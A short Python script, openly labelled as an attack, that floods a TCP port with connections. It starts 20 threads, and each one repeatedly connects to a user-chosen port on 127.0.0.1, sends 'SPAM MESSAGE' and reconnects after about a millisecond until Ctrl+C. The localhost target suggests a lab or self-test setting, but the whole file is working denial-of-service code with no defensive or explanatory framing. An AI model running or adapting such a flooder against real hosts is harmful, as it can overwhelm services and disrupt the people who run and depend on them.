import socket
import threading
import time

HOST = "127.0.0.1"
PORT = int(input("Enter target port: "))

RUNNING = True


def attack():
    while RUNNING:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((HOST, PORT))
            s.send(b"SPAM MESSAGE")
            s.close()

            # Very small delay to simulate message flooding
            time.sleep(0.001)

        except Exception:
            pass


for _ in range(20):
    threading.Thread(target=attack, daemon=True).start()

print("Attack started. Press Ctrl + C to stop.")

try:
    while True:
        time.sleep(1)

except KeyboardInterrupt:
    RUNNING = False
    print("\nAttack stopped.")